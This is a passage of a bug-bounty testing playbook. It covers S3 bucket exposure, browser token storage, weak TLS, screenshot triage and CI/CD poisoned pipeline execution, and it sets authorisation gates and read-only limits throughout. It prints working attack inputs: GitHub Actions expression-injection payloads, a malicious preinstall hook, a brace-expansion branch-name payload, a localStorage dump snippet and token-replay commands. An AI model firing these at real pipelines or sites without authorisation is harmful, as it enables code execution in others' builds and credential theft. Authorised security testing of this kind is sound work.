8. **Write test: reference-only by default.** An object PUT leaves persistent state on the target, so the default proof of writability is step 6 (an ACL or policy granting WRITE to `AllUsers`/`AuthenticatedUsers`) and the report stops there. Stage a write only when the program policy explicitly allows a write-proof upload, step 6 could not settle it, **and** the operator approves and fires it: one new, uniquely named, harmless text object (pre-check GET returns 404), e.g. `aws s3api put-object --bucket <b> --key bbtest-<handle>-<rand>.txt --body proof.txt --no-sign-request`, then one `curl -s https://<b>.s3.amazonaws.com/bbtest-<handle>-<rand>.txt`. Never a path the app serves (no `.js`/`.css`/`.html`, nothing under an asset prefix). Report the key so the program can remove it; delete your own marker only if the program asks.
9. **Size the impact.**
   - Which in-scope pages load from this bucket? `grep -rhoE '<script[^>]+src="https?://<b>[^"]+"' recon/` shows whether writable means script execution site-wide.
   - What does the listing contain (one redacted record)?
   - Is it CloudFront-fronted, so that the direct bucket host bypasses signed URLs or WAF? See [cloud-ssrf.md](../../../methodology/cards/vuln/cloud-ssrf.md) for credential-chain context only.
**Oracle:** an unsigned `curl` from a clean context returns `ListBucketResult` with keys, or the object bytes (hash recorded), or an ACL document granting `AllUsers`/`AuthenticatedUsers`. Negative control: a sibling private path or bucket returns `AccessDenied`. For the auth-users variant, the same request unsigned returns 403 and signed by an unrelated account returns 200. For a write (only where step 8 was authorised), the unique marker key did not exist before the PUT (a pre-check GET returned 404) and exists after it.
**Floor:**
- Never overwrite, modify or delete existing objects. Never change ACLs or policies (`put-bucket-acl`, `--acl public-read`).
- No bulk sync (`aws s3 sync`/`cp --recursive`). Listing is capped at 5 keys. Read exactly one object, redacted.
- Secrets found in objects are reported, never used. A writable JS bucket is proven via the ACL (or an authorised step-8 marker at a non-served key), never by altering served JS.
- No name brute-forcing of buckets the target does not demonstrably own.
**Bypasses / variants:**
- Path-style (`s3.amazonaws.com/<b>`) vs virtual-hosted endpoints.
- Regional, dualstack and `s3-website` endpoints may have different behaviour.
- `?versions` / `list-object-versions` lists deleted object versions, which often still hold "removed" files.
- `?prefix=` narrowing on huge buckets.
- Azure static-site `$web` container.
- GCS `allUsers` objects inside a private bucket.
- Firebase storage rules (`allow read, write: if true`), see [firebase-realtime-database.md](../../../methodology/cards/vuln/firebase-realtime-database.md).
- Upload flows' direct-to-bucket policy weaknesses are in [file-upload.md](../../../methodology/cards/vuln/file-upload.md).
- An allow-listed bucket in CSP can be abused if writable ([content-security-policy-csp-bypass.md](../../../methodology/cards/vuln/content-security-policy-csp-bypass.md)).
**Related:** [file-upload.md](../../../methodology/cards/vuln/file-upload.md) · [domain-subdomain-takeover.md](../../../methodology/cards/vuln/domain-subdomain-takeover.md) · [cloud-ssrf.md](../../../methodology/cards/vuln/cloud-ssrf.md) · [firebase-realtime-database.md](../../../methodology/cards/vuln/firebase-realtime-database.md) · [content-security-policy-csp-bypass.md](../../../methodology/cards/vuln/content-security-policy-csp-bypass.md) · [reconnaissance-and-threat-intelligence-apis.md](../../../methodology/cards/recon/reconnaissance-and-threat-intelligence-apis.md) · [external-recon-methodology.md](../../../methodology/cards/recon/external-recon-methodology.md) · skills `cloud-misconfig`, `cloud-iam-deep`, `subdomain`, `info-and-document-disclosure`
**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/htb-academy-part-3-information-gathering-web-edition/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-3/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-21-information-disclosure/

---

<a id="browser-storage-review"></a>
## Browser storage review
**Fire when you see:** an SPA sending `Authorization: Bearer` (the token must live somewhere JS can read); keys such as `token`, `access_token`, `id_token`, `refresh_token`, `jwt`, `auth`, `persist:root`, `user`, `profile`; `firebaseLocalStorageDb` or `@@auth0spajs@@`/`oidc.user:` keys; service-worker registration or Cache API use; "remember me"; PWAs and offline mode (WSTG-CLNT-12).
**Why it matters / ceiling:** client storage is readable by any script on the origin, so every XSS or compromised third-party script becomes token theft, and the stolen token keeps working after the tab closes. On its own this is usually Informational/best-practice. It becomes reportable when chained (demonstrated XSS reading it), when the stored token **stays valid server-side after logout**, or when one user's data persists into the next user's session on a shared device.
**Test steps:**
1. **P0 precondition.** Chrome profile logged in as controlled A, with the network log recording. Load `bb-browser-ops` and `bb-authed-preflight` first. Take a storage snapshot logged out, after login, and after logout.
2. **Dump** (read-only console snippet; save the output to evidence):
   ```js
   (async()=>{const o={origin:location.origin,local:{...localStorage},session:{...sessionStorage},cookie:document.cookie,
    idb:(await indexedDB.databases?.()||[]).map(d=>d.name),caches:await caches.keys().catch(()=>[]),
    sw:(await navigator.serviceWorker?.getRegistrations?.()||[]).map(r=>r.scope)};
    console.log(JSON.stringify(o,null,1))})()
   ```
   Expect: the key list. Next: classify.
3. **Classify each value.**
   - Bearer/JWT: match against the `Authorization` header in captured requests; decode `exp`.
   - Refresh token: long-lived, the highest value.
   - `id_token`, CSRF token.
   - PII: email, phone, address, DOB, card fragments.
   - Secrets: real API keys. A Firebase web config is public by design and not a finding.
   - Client-trusted role flags (`isAdmin`, `plan:"pro"`): flip and reload to test client-side controls.
   - For IndexedDB, open DevTools → Application → IndexedDB. Firebase Auth keeps a refresh token in `firebaseLocalStorageDb`.
4. **Compare with cookies.** Is the session also, or only, an HttpOnly cookie? If the API accepts the localStorage bearer by itself (replay `curl -H "Authorization: Bearer $T" https://$API/me` with no cookies → 200), any same-origin XSS yields a portable credential. Record this as a chain input.
5. **Logout clearing and server-side revocation.**
   - Click logout and re-dump: the token or PII still present means client residue.
   - Replay a captured authed request with the pre-logout token: `curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $OLD" https://$API/me`. 200 means the token is not revoked. Test the refresh token too: does `POST /token` with the old refresh token still mint new tokens? The JWT lifecycle detail is in [hacking-jwt-json-web-tokens.md](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md).
6. **Cache API / service worker.** `for (const k of await caches.keys()) console.log(k,(await (await caches.open(k)).keys()).map(r=>r.url))`: authenticated API responses (`/api/me`, `/api/messages`) cached and still present after logout can be read on a shared device. Also check authenticated pages for `Cache-Control: no-store` (bfcache/back-button). See [abusing-service-workers.md](../../../methodology/cards/vuln/abusing-service-workers.md).
7. **Cross-account residue.** In the same browser, log out of A and log in as B. Does B's UI show A's data (persisted Redux/Pinia state, drafts, cached lists, IndexedDB rows keyed without a user id)? Expect: A's canary visible to B, which is a cross-user leak on shared devices.
8. **Reach and chain.**
   - List the scripts that share the origin: `[...document.scripts].map(s=>s.src).filter(Boolean)`. Every third-party script there can read storage.
   - Check `postMessage` listeners that echo storage ([postmessage-vulnerabilities.md](../../../methodology/cards/vuln/postmessage-vulnerabilities.md)).
   - If an XSS exists on the origin, the benign proof is `console.log(Object.keys(localStorage), (localStorage.token||'').length)`, showing names and length only ([xss-cross-site-scripting.md](../../../methodology/cards/vuln/xss-cross-site-scripting.md), [dom-xss.md](../../../methodology/cards/vuln/dom-xss.md)).
**Oracle:**
- After login, a repeatable dump shows key K whose value equals the bearer in captured traffic.
- After logout, K is either still present, or the old K replay returns 200, while the negative control returns 401: a token the app has revoked (for example after a password change), or a malformed token.
- For residue, B's session renders A's canary.
- A fresh, never-logged-in profile shows no K.
**Floor:** controlled accounts only. Console snippets are read-only (no storage writes except the role-flag flip on your own account). Never paste token values into reports; show prefix, length and `exp`, redacted (skill `evidence-hygiene`). XSS proof reads key names or length only. Never exfiltrate to an external host, and never use `alert()`. Do not test on shared or public machines with real users' sessions.
**Bypasses / variants:**
- Token copied from sessionStorage to localStorage only when "remember me" is ticked.
- Tokens in the URL fragment (`#access_token=`) persisting in history and Referer ([oauth-to-account-takeover.md](../../../methodology/cards/vuln/oauth-to-account-takeover.md)).
- `window.name` carrying state across origins.
- Legacy WebSQL.
- Extensions' `chrome.storage` ([browser-extension-pentesting-methodology.md](../../../methodology/cards/vuln/browser-extension-pentesting-methodology.md)).
- Electron/desktop shells keep localStorage on disk.
- Sandboxed or user-content subdomains that share the origin's storage.
**Related:** [hacking-jwt-json-web-tokens.md](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md) · [oauth-to-account-takeover.md](../../../methodology/cards/vuln/oauth-to-account-takeover.md) · [hacking-with-cookies.md](../../../methodology/cards/vuln/hacking-with-cookies.md) · [abusing-service-workers.md](../../../methodology/cards/vuln/abusing-service-workers.md) · [xss-cross-site-scripting.md](../../../methodology/cards/vuln/xss-cross-site-scripting.md) · [dom-xss.md](../../../methodology/cards/vuln/dom-xss.md) · [postmessage-vulnerabilities.md](../../../methodology/cards/vuln/postmessage-vulnerabilities.md) · skills `jwt`, `cookie-security`, `xss`, `bb-browser-ops`, `bb-authed-preflight`, `evidence-hygiene`
**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-12-client-side/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-10-weak-cryptography/

---

<a id="weak-tls-cleartext-transport"></a>
## Weak TLS & cleartext transport
**Fire when you see:** `http://` answering with app content (not a 301 to https); `Set-Cookie` for the session without `; Secure`; missing or short `Strict-Transport-Security`, or HSTS without `includeSubDomains` while some `http://sub.T` exists; `ws://` in JS; `<form action="http://`; `WWW-Authenticate: Basic` on HTTP; tokens in query strings (`?token=`, `?access_token=`, `?api_key=`, `?session=`); old TLS (`TLSv1.0`, `TLSv1.1`), 3DES/RC4/CBC-only suites, expired or mismatched certs on admin ports; `cleartextTrafficPermitted="true"` in a mobile app (WSTG-CRYP-01/03).
**Why it matters / ceiling:** a network-positioned attacker reads or alters what is sent in clear. The realistic ceiling is a session cookie or credential sent over HTTP, which means session hijack by a MitM. Cipher, protocol and HSTS findings alone are excluded or Informational in most programs. Treat them as a coverage row and as **chain inputs**: missing `includeSubDomains` enables cookie tossing; a non-Secure cookie plus an HTTP listener enables session theft; tokens in URLs leak through Referer.
**Test steps:**
1. **P0 precondition.** Read the program policy for exclusions ("SSL/TLS best practices", "missing HSTS"). Proceed for coverage, but stage for report only if steps 4-7 produce credential or token exposure.
2. **TLS scan** (operator-launched, one host at a time, once): `testssl.sh --quiet --sneaky --severity LOW --jsonfile-pretty tls-$H.json https://$H`, or `sslscan --no-colour $H:443`, or `nmap --script ssl-enum-ciphers,ssl-cert -p 443,8443 $H`. Expect: protocols, suites, cert facts, known-vuln checks. Next: harvest new hostnames from cert SANs (`jq` on the JSON or `openssl x509 -noout -ext subjectAltName`) for recon.
3. **Cert / listener sanity.** Expired, self-signed or name-mismatched certs on in-scope production or admin ports. Run `testssl.sh --starttls smtp $MX:25` only if mail hosts are in scope. Note: weaker TLS on non-443 admin ports than on the main site points to forgotten infrastructure.
4. **HTTP listener behaviour.** `curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' http://$H/` and `http://$H/login`. A 200 with app content means the app is served in clear. Then check whether credentials are processed over HTTP: `curl -si http://$H/login -X POST -d 'username=<A-username>&password=WRONG-deliberately'`. Use a deliberately wrong password and never send a real one over clear text. An app-level "invalid password" response (rather than a redirect) proves the login handler accepts HTTP.
5. **Cookie `Secure` flag.** Capture the login `Set-Cookie`. If the session cookie lacks `Secure`, load `http://$H/` in Chrome as A and check the network log: the request to `http://` carries `Cookie: session=…`. That is the cleartext-session proof. HSTS (with `preload`) can prevent it in browsers that have seen or preloaded the header, so test a fresh profile and the HSTS preload status (hstspreload.org).
6. **HSTS gaps as chain inputs.** The header check itself is in [special-http-headers.md](../../../methodology/cards/vuln/special-http-headers.md). The delta: HSTS on `www` but not on the apex; `max-age=0`; HSTS sent only on some paths; no `includeSubDomains` while an `http://` subdomain exists. The last one feeds [cookie-tossing.md](../../../methodology/cards/vuln/cookie-tossing.md), because a MitM'd HTTP subdomain can set parent-domain cookies.
7. **Secrets in URLs and insecure sub-channels.**
   - In saved HARs: `jq -r '.log.entries[].request.url' *.har | grep -E '[?&](token|access_token|id_token|api_key|key|session|sid|auth|code|password)='`. These leak via Referer, logs and history ([referer-header-and-referrer-policy.md](../../../methodology/cards/vuln/referer-header-and-referrer-policy.md)).
   - In bundles: `rg -n 'ws://|http://(api|auth|login|ws)' recon/js/` ([websocket-attacks.md](../../../methodology/cards/vuln/websocket-attacks.md)).
   - Active mixed content on authenticated pages (covered by special-http-headers).
8. **Rank and record.** Report-grade: credential or session cookie transmitted over HTTP for an in-scope host (step 4/5 proof); long-lived token in URLs that reach third parties; invalid cert on a production login. Everything else: coverage row "tested, config-only", kept as chain input.
**Oracle:** the testssl JSON fields (protocol/cipher/cert IDs) reproduce identically on a validator re-run. For cleartext, the saved HAR shows an `http://` request carrying `Cookie: <session>` or a credential body, reproducible from a fresh profile. Negative control: the same flow over `https://` with a `Secure` cookie, or after HSTS is cached, sends nothing in clear.
**Floor:**
- No MitM of anyone else's traffic: no ARP or DNS spoofing on shared networks, no public Wi-Fi interception. Demonstrate only with your own browser and your own account, from the browser's own network log.
- No DoS-class TLS tests (renegotiation floods, repeated full scans).
- If Heartbleed or a similar memory-read is flagged, stop at detection. Never pull memory, which can contain other users' data.
- Never send a real password over HTTP to prove the point.
**Bypasses / variants:**
- First-visit window when the host is not preloaded.
- HTTP on alternative ports (`:8080`) without redirect.
- API host without HSTS while the web host has it.
- Mobile app with `cleartextTrafficPermitted` or `NSAllowsArbitraryLoads` hitting `http://api.`.
- `Upgrade-Insecure-Requests` relied on instead of redirects.
- Downgraded redirect chains (`https → http → https`) that expose cookies mid-chain.
**Related:** [special-http-headers.md](../../../methodology/cards/vuln/special-http-headers.md) · [hacking-with-cookies.md](../../../methodology/cards/vuln/hacking-with-cookies.md) · [cookie-tossing.md](../../../methodology/cards/vuln/cookie-tossing.md) · [referer-header-and-referrer-policy.md](../../../methodology/cards/vuln/referer-header-and-referrer-policy.md) · [websocket-attacks.md](../../../methodology/cards/vuln/websocket-attacks.md) · [pentesting-web.md](../../../methodology/cards/tech/pentesting-web.md) · skills `cookie-security`, `websocket`, `apk-redteam-pipeline`, `bb-browser-ops`
**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-10-weak-cryptography/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/

---

<a id="screenshot-triage-at-scale"></a>
## Screenshot triage at scale
**Fire when you see:** a live-host list too large to browse by hand (tens to thousands of `httpx` hits), many non-standard ports (8000/8080/8443/9000/10000), a fresh CT or subdomain batch, or a re-run of the estate after time away.
**Why it matters / ceiling:** screenshots are not findings. They decide where the next hour goes. Done well, they surface within minutes the one unauthenticated dashboard, staging clone, default-install page or takeover signature hidden among hundreds of identical CDN pages. The ceiling is whatever the follow-up card proves.
**Test steps:**
1. **P0 precondition.** Input is the scope-filtered live list only; filter out-of-scope hosts *before* capture. Each capture is a full headless page load (active recon), so it is operator-launched, low-thread and rate-capped. Turn off any active modules. EyeWitness `--active-scan` attempts default-credential logins, so do not use it.
2. **Build the URL list with ports:** `httpx -l subs.txt -p 80,443,8000,8008,8080,8081,8088,8443,8888,9000,9090,9443,10000 -rl 10 -silent -o urls.txt`, or from nmap: `nmap -p 80,443,8000,8080,8180,8888,10000 --open -oX web.xml -iL hosts.txt`. Expect: URLs with schemes. Next: capture.
3. **Capture.** Persist the db, PNGs and headers under `recon/<pass>-<date>/shots/`.
   - `gowitness scan file -f urls.txt --write-db`, browsed with `gowitness report server` (v3 syntax; v2 is `gowitness file -f urls.txt`).
   - Or `EyeWitness.py --web -f urls.txt -d ew-out --no-prompt --timeout 15 --threads 4`.
   - Or `cat urls.txt | aquatone -out aq-out -threads 4` (unmaintained, but its similarity clustering is useful).
4. **Cluster** so you review groups, not pages:
   - `httpx -l urls.txt -title -favicon -hash md5 -server -td -sc -cl -json -o fp.json`
   - `jq -r '[.favicon // "-", .title // "-", .webserver // "-"] | @tsv' fp.json | sort | uniq -c | sort -n`
   - Singletons and small clusters are outliers: review them first. Large clusters are CDN, parking or SSO defaults: sample one each. Also use aquatone "pages by similarity" or the EyeWitness category view.
5. **Classify each cluster and route it:**
   - **Unauthenticated functional UI** (Kibana Discover, Grafana with anonymous access, Jenkins dashboard showing "Manage Jenkins", Swagger UI, Prometheus, Spring Boot Admin, Elasticsearch/Adminer/phpMyAdmin without login, RabbitMQ overview) → [debug-and-admin-endpoints.md](../../../methodology/cards/tech/debug-and-admin-endpoints.md), [swagger-openapi-ui.md](../../../methodology/cards/tech/swagger-openapi-ui.md), [grafana.md](../../../methodology/cards/tech/grafana.md).
   - **Product login panels:** Jenkins, GitLab, Jira/Confluence ([jira.md](../../../methodology/cards/tech/jira.md)), Tomcat manager ([tomcat.md](../../../methodology/cards/tech/tomcat.md)), Zabbix ([zabbix.md](../../../methodology/cards/tech/zabbix.md)), Proxmox ([proxmox-ve.md](../../../methodology/cards/tech/proxmox-ve.md)), Splunk/PRTG/WebLogic/SonarQube/Harbor/MinIO, VPN portals (Citrix [citrix-netscaler.md](../../../methodology/cards/tech/citrix-netscaler.md), FortiGate SSL VPN, GlobalProtect, Pulse/Ivanti: skill `enterprise-vpn-attack`), and the FortiWeb WAF management plane ([fortinet-fortiweb.md](../../../methodology/cards/tech/fortinet-fortiweb.md); FortiWeb is the WAF, not the FortiGate VPN). Get the version from footer, about page or static asset paths, then look for unauthenticated routes and CVE leads (`unreached` until proven). Default-credential logins are reference-only: the vendor admin account is not a controlled account. Stage one only if the program policy explicitly permits default-credential checks, then one attempt per product, operator-fired, stopping at the post-login landing page (never a script console, plugin upload or settings page).
   - **Staging/dev clones** of the main app (banner, older UI, `staging`/`uat` in title) → hunt these first. They are often older and often outside the WAF.
   - **Error and debug pages** (Whitelabel, Werkzeug, Ignition, Django yellow page, ASP.NET YSOD, stack traces) → the generic information disclosure playbook and the framework card.
   - **Takeover signatures** (`NoSuchBucket`, "There isn't a GitHub Pages site here", "no such app", Fastly unknown domain) → [domain-subdomain-takeover.md](../../../methodology/cards/vuln/domain-subdomain-takeover.md).
   - **401/403/Basic-realm pages** → [403-and-401-bypasses.md](../../../methodology/cards/vuln/403-and-401-bypasses.md). The realm string often names the product.
   - **"Index of /"** → information disclosure.
   - **Default server pages** (IIS/Apache/nginx/Tomcat welcome) → forgotten host: content discovery, vhost brute with the right `Host`, and check whether the default vhost serves another app.
   - **Parked pages, CDN defaults, bot-challenge interstitials** → drop or mark unknown. Never bypass the challenge.
6. **Rank.** Order: unauthenticated functional access > known product with exact version > staging clone > admin-product login > error/listing > default page. Tie-breakers: direct IP rather than CDN-fronted, non-standard port, newest CT certificate date, unusual favicon hash (pivot with Shodan `http.favicon.hash:<mmh3>` for sibling hosts, scope permitting). Write the ranking into the engagement coverage model's host ranking.
7. **Drift.** Re-run on a schedule and diff `fp.json` (title/hash/favicon) against the last pass: `jq -r '[.url,.title,.hash.body_md5]|@tsv' fp.json | sort > fp.tsv; comm -13 old.tsv fp.tsv`. New or changed rows mean a new deploy, so jump the queue. For bundle-level drift on known hosts, use `bb-js-drift-check`.
8. **Hand-off record per ranked host:** URL, title, product/version, screenshot path, cluster ID, the next card to open, status `untested`. The test plan picks it up from there.
**Oracle:** triage produces leads, so the confirming oracle belongs to the follow-up card. Reproducibility check for the lead itself: re-capturing the same URL gives the same title and body hash (or the same perceptual cluster). Negative control: a random path on the same host shows that host's baseline, not the interesting page, so the observation is route-specific rather than a catch-all.
**Floor:**
- No login attempts of any kind from the tooling. No clicking through unauthenticated dashboards beyond the landing view: screenshots are read-only. Any state-changing control is off limits; an exposed code-execution surface (Jenkins `/script`, Grafana/Kibana consoles, Spring Boot Admin) is reported from the landing view and never run.
- Screens of exposed dashboards may show real-user data: redact it in anything kept or shipped, one record proves exposure.
- Never screenshot out-of-scope hosts. Keep threads low; saturate the surface, never the server.
**Bypasses / variants:**
- IP-only hosts: capture again with the right `Host` header (vhost) because the default vhost hides the app.
- Both `http://` and `https://` for each host.
- SPA blank screenshots: raise the delay or wait (`--delay`/`--timeout`), or use `httpx -title` from the JS-rendered title.
- Mobile User-Agent captures can reveal a different app.
- Very large estates: cluster first on `httpx` favicon/title/hash and screenshot one member per cluster only.
**Related:** [external-recon-methodology.md](../../../methodology/cards/recon/external-recon-methodology.md) · [debug-and-admin-endpoints.md](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [domain-subdomain-takeover.md](../../../methodology/cards/vuln/domain-subdomain-takeover.md) · [403-and-401-bypasses.md](../../../methodology/cards/vuln/403-and-401-bypasses.md) · [swagger-openapi-ui.md](../../../methodology/cards/tech/swagger-openapi-ui.md) · [uncovering-cloudflare.md](../../../methodology/cards/tech/uncovering-cloudflare.md) · skills `web2-recon`, `tech-infra-appliances`, `enterprise-vpn-attack`, `tech-cms-apps`, `tech-java-jvm`, `bb-js-drift-check`, `bb-doctrine-recon`
**Sources:** https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-5-web-hacking-reconnaissance/ · https://3bdo-fathi.github.io/posts/building-recon-dns-enumeration-framework/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-16/

---

# CI/CD, common admin apps, thick clients & process

> Supplementary playbooks for topics that have no technique card. Each one adds only what the linked cards don't already cover. Every request below is *staged* for the operator to fire. Capture follows Floor §1.7 (Chrome network log → HAR in `evidence/`; CLI output saved raw). `A` = attacker account and `B` = victim account; both belong to the operator. Secrets found anywhere in this file's workflows are **reported, never used** (Floor §1.3). Any version→CVE match stays `unreached` until demonstrated.

---

<a id="cicd-poisoned-pipeline-execution"></a>
## CI/CD poisoned pipeline execution (GitHub Actions, GitLab CI, Jenkinsfile, Azure Pipelines)
**Fire when you see:** a public repo owned by an in-scope org (`github.com/<org>`, `gitlab.com/<group>`, self-hosted GitLab `/explore`), and inside it `.github/workflows/*.yml` with `on: pull_request_target`, `on: workflow_run`, `on: issue_comment`, `on: issues`, or `on: discussion`; `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}`, `head.ref`, `github.head_ref`, or `refs/pull/<n>/merge`; `run:` lines that interpolate `${{ github.event.issue.title }}`, `.issue.body`, `.comment.body`, `.pull_request.title`, `.pull_request.body`, `.pull_request.head.ref`, `.pull_request.head.label`, `.review.body`, `.head_commit.message`, `.head_commit.author.email`, `.commits[*].message`, `.pages[*].page_name`, `github.head_ref`; `runs-on: self-hosted` (or custom labels) on a public repo; no top-level `permissions:` block, or `permissions: write-all`; `secrets: inherit`; `id-token: write`; `uses: owner/action@v1`, `@main`, or `@master` instead of a 40-hex SHA; `actions/download-artifact` or `dawidd6/action-download-artifact` in a `workflow_run` job followed by `unzip`, `bash`, `npm`, or `source`; `.gitlab-ci.yml` with `$CI_MERGE_REQUEST_TITLE`, `$CI_COMMIT_MESSAGE`, `$CI_COMMIT_BRANCH`, or `$CI_MERGE_REQUEST_SOURCE_BRANCH_NAME` inside `script:`; `Jenkinsfile` with `sh "... ${env.CHANGE_TITLE} ..."` (Groovy double-quote interpolation) or a multibranch job that discovers fork PRs; `azure-pipelines.yml` with `pr:` triggers and "Make secrets available to builds of forks"; public Actions run logs containing `***` masks next to secret names.

**Why it matters / ceiling:** attacker-authored code or text runs inside the target's build. At the top of the ladder it runs with repo secrets, a write-scoped `GITHUB_TOKEN` (push to the default branch, release tampering), cloud OIDC credentials, or a persistent self-hosted runner on the internal network, which is a supply-chain compromise of every consumer. The bounty-demonstrable ceiling is much lower: a benign marker executed in the target's pipeline, plus the documented token scope. Nothing beyond that is staged.

**Test steps:**
1. **P0 precondition.** The program must explicitly scope its source repos or CI (for example "github.com/<org>/* in scope", or a written OK from the program for PR-based testing). Opening a PR or issue on a public repo is public content. Without that authorization, steps 2–5 are a desk review and the output is a lead for the operator to raise with the program, never a fired test. → Not scoped: stop after step 5 and record the lead as `unreached`.
2. **Enumerate the workflows without cloning everything.** Run the dorks in `wide-source-code-search` (`org:<org> path:.github/workflows "pull_request_target"`, etc.). Then shallow-clone each hit and statically analyse it: `git clone --depth 1 https://github.com/<org>/<repo> && zizmor --format plain <repo>/.github/workflows/ > recon/ci/<repo>.zizmor.txt; actionlint -shellcheck= <repo>/.github/workflows/*.yml >> recon/ci/<repo>.zizmor.txt`. `poutine analyze_local <repo>` also covers GitLab and Azure. Expect: findings tagged `dangerous-triggers`, `template-injection`, `artipacked`, `excessive-permissions`, `unpinned-uses`, `self-hosted-runner`. → Continue with the shapes that tools commonly miss, below.
3. **Classify each hit into one PPE shape, by reading the YAML.**
   - **(a) Pwn request:** `pull_request_target` or `issue_comment`, then `actions/checkout` of the PR head, then anything that executes repo content (`npm install` runs `preinstall` scripts, `make`, `pip install .`, `./gradlew`, `pytest` conftest, `go generate`, a local `uses: ./.github/actions/x`).
   - **(b) Expression injection:** `${{ <attacker field> }}` placed directly in `run:`, or in `actions/github-script` `script:`, where the trigger lets an outsider set that field.
   - **(c) Artifact or cache poisoning:** a `workflow_run` job that downloads the artifact of an untrusted `pull_request` run and executes or `unzip`s it into the workspace, or an `actions/cache` key that a fork can write.
   - **(d) Runner exposure:** `pull_request` on `self-hosted` in a public repo.
   - **(e) Token scope:** no `permissions:` key. Repos and orgs created before 2023-02 commonly default to read/write.

   Record trigger, gate (`if: github.event.pull_request.head.repo.full_name == github.repository`, `author_association`, labels, environment approval) and secret names referenced. → A gate that actually blocks forks means refuted for that job. Write it back.
4. **Check the gates that decide reachability.** Is the trigger reachable by an outsider? `pull_request_target`, `issues`, and `issue_comment` run for anyone, with no first-time-contributor approval. Plain `pull_request` from a fork is approval-gated by repo setting and gets no secrets. Look at the public Actions tab (`https://github.com/<org>/<repo>/actions?query=event%3Apull_request_target`) for past runs triggered by outsiders. That shows reachability without firing anything. → Reachable and ungated: candidate.
5. **Fix the marker and expected output before any fire.** Generate `M=ppe-$(uuidgen | cut -c1-8)` and its base64, `echo -n "$M" | base64`. The proof must show **decoded** text in the log that never appeared literally in your input. That is deterministic evidence of execution rather than echo.
6. **(authorised only) Expression injection, shape b.** From controlled account A, open an issue or PR (whichever field the workflow reads) whose title is `x$(echo <BASE64_OF_M> | base64 -d)`. For JS sinks in `github-script` use `x"+console.log(atob("<BASE64_OF_M>"))+"`. Expect: the job log on the target's Actions tab prints `ppe-xxxxxxxx` (decoded), which proves your text became shell or JS. → Save the run URL and the raw log (`gh run view <id> -R <org>/<repo> --log > evidence/ppe-run-<id>.log`). Stop: one marker run, then close the issue or PR.
7. **(authorised only) Pwn request, shape a.** In A's fork, add a single benign step to the code the target workflow executes. For example, in `package.json` add `"preinstall": "echo $(echo <BASE64_OF_M> | base64 -d)"`. Add nothing else: no `env`, no `printenv`, no network calls. Open the PR. Expect: the decoded marker appears in the `pull_request_target` run log. To document token scope without using it, cite the workflow's `permissions:` block or its absence, plus the "GITHUB_TOKEN Permissions" section the runner prints in the job's "Set up job" log group. → Close the PR, delete the fork branch, stop.
8. **Artifact poisoning (c) and self-hosted (d) are desk-only unless the program grants written permission for them specifically.** Both run code on infrastructure that persists: the default branch's workspace and the target's runner host. Report the YAML evidence and the reachability proof from step 4 as the finding candidate and let the program choose whether to authorise a marker.
9. **Equivalents outside GitHub (same ladder, desk first).**
   - **GitLab:** a fork MR pipeline runs in the parent project only when a maintainer triggers it ("Run pipeline" on the MR). Protected variables are exposed only on protected refs. Injection shape: `script: - echo "$CI_MERGE_REQUEST_TITLE"` is safe as a variable, but `eval`, `sh -c "...$CI_COMMIT_MESSAGE..."`, or YAML anchors that build commands are not.
   - **Jenkins multibranch:** "Discover pull requests from forks" with Trust = "Everyone" means the fork's own Jenkinsfile runs. With the stricter trust settings, the target's Jenkinsfile still builds the fork's code, so build scripts remain shape (a). `sh "${env.CHANGE_TITLE}"` is Groovy-interpolated before the shell sees it.
   - **Azure:** look for `pr:` triggers in `azure-pipelines.yml` plus the "Make secrets available to builds of forks" toggle. The settings page itself needs project access; from outside, infer it from public fork-PR run logs on `dev.azure.com/<org>/<project>/_build` (verify).

**Oracle:** the validator opens the saved run URL or the raw log and finds the **decoded** marker `ppe-xxxxxxxx` printed by a job of the target repository (the repo owner shown in the run header is the target org, and the trigger event is the one claimed). The input artefact (issue title / fork diff) contains only the base64 form. **Negative control:** an earlier run of the same workflow on a maintainer PR with no marker, or a fork PR on a job whose `if:` gate blocks forks, shows no decoded string.

**Floor:** never print, `env`-dump, base64-encode, or exfiltrate secrets or `GITHUB_TOKEN`. Never use the token, even to push a harmless branch. Never touch self-hosted runners, caches, or artifacts without explicit written authorisation for that shape. Never publish a package or tag a release. One marker run per shape, then close and clean up. The CrowdStrike/SolarWinds narratives and maintainer-takeover examples in the sources are reference only. Registering a deleted namespace referenced by `uses:` (repojacking) is a claim and follows the dependency-confusion card's authorisation and beacon-only rules.

**Bypasses / variants:**
- Gate bypass by TOCTOU: a label or approval gate checks the PR, then the job checks out `head.ref` (a branch name), so you push a new commit after approval. Pinning `head.sha` at approval time is the fix. Flag it as a hypothesis.
- Branch names cannot contain spaces but can contain `;`, `{`, `}`, `$`, and `|`. Use brace expansion to avoid spaces: a branch named `a;{echo,<b64>}|{base64,-d};` reaches a `run:` that interpolates `github.head_ref`.
- Quote context matters. If the sink is `run: echo '${{ ... }}'`, break out first: `x'$(echo <b64>|base64 -d)'`. Inside `"..."` or unquoted contexts, plain `$(...)` works.
- `actions/github-script` with `${{ }}` inside JS is JS injection. `GITHUB_ENV` writes of attacker text containing newlines inject env vars (for example `BASH_ENV`, `LD_PRELOAD`) into later steps; the runner refuses `NODE_OPTIONS` there (verify). `GITHUB_OUTPUT` writes forge step outputs that later steps may interpolate. The proof stays the decoded marker in the log; never use the injected variable to reach secrets.
- Mutable `uses:` tags on an action whose owner account was deleted or renamed = repojacking lead. Third-party actions that themselves have injection = transitive PPE.
- `id-token: write` plus a cloud trust policy whose `sub` condition is `repo:<org>/*:*` lets any workflow in any org repo assume the role (desk lead; read the IaC if public).
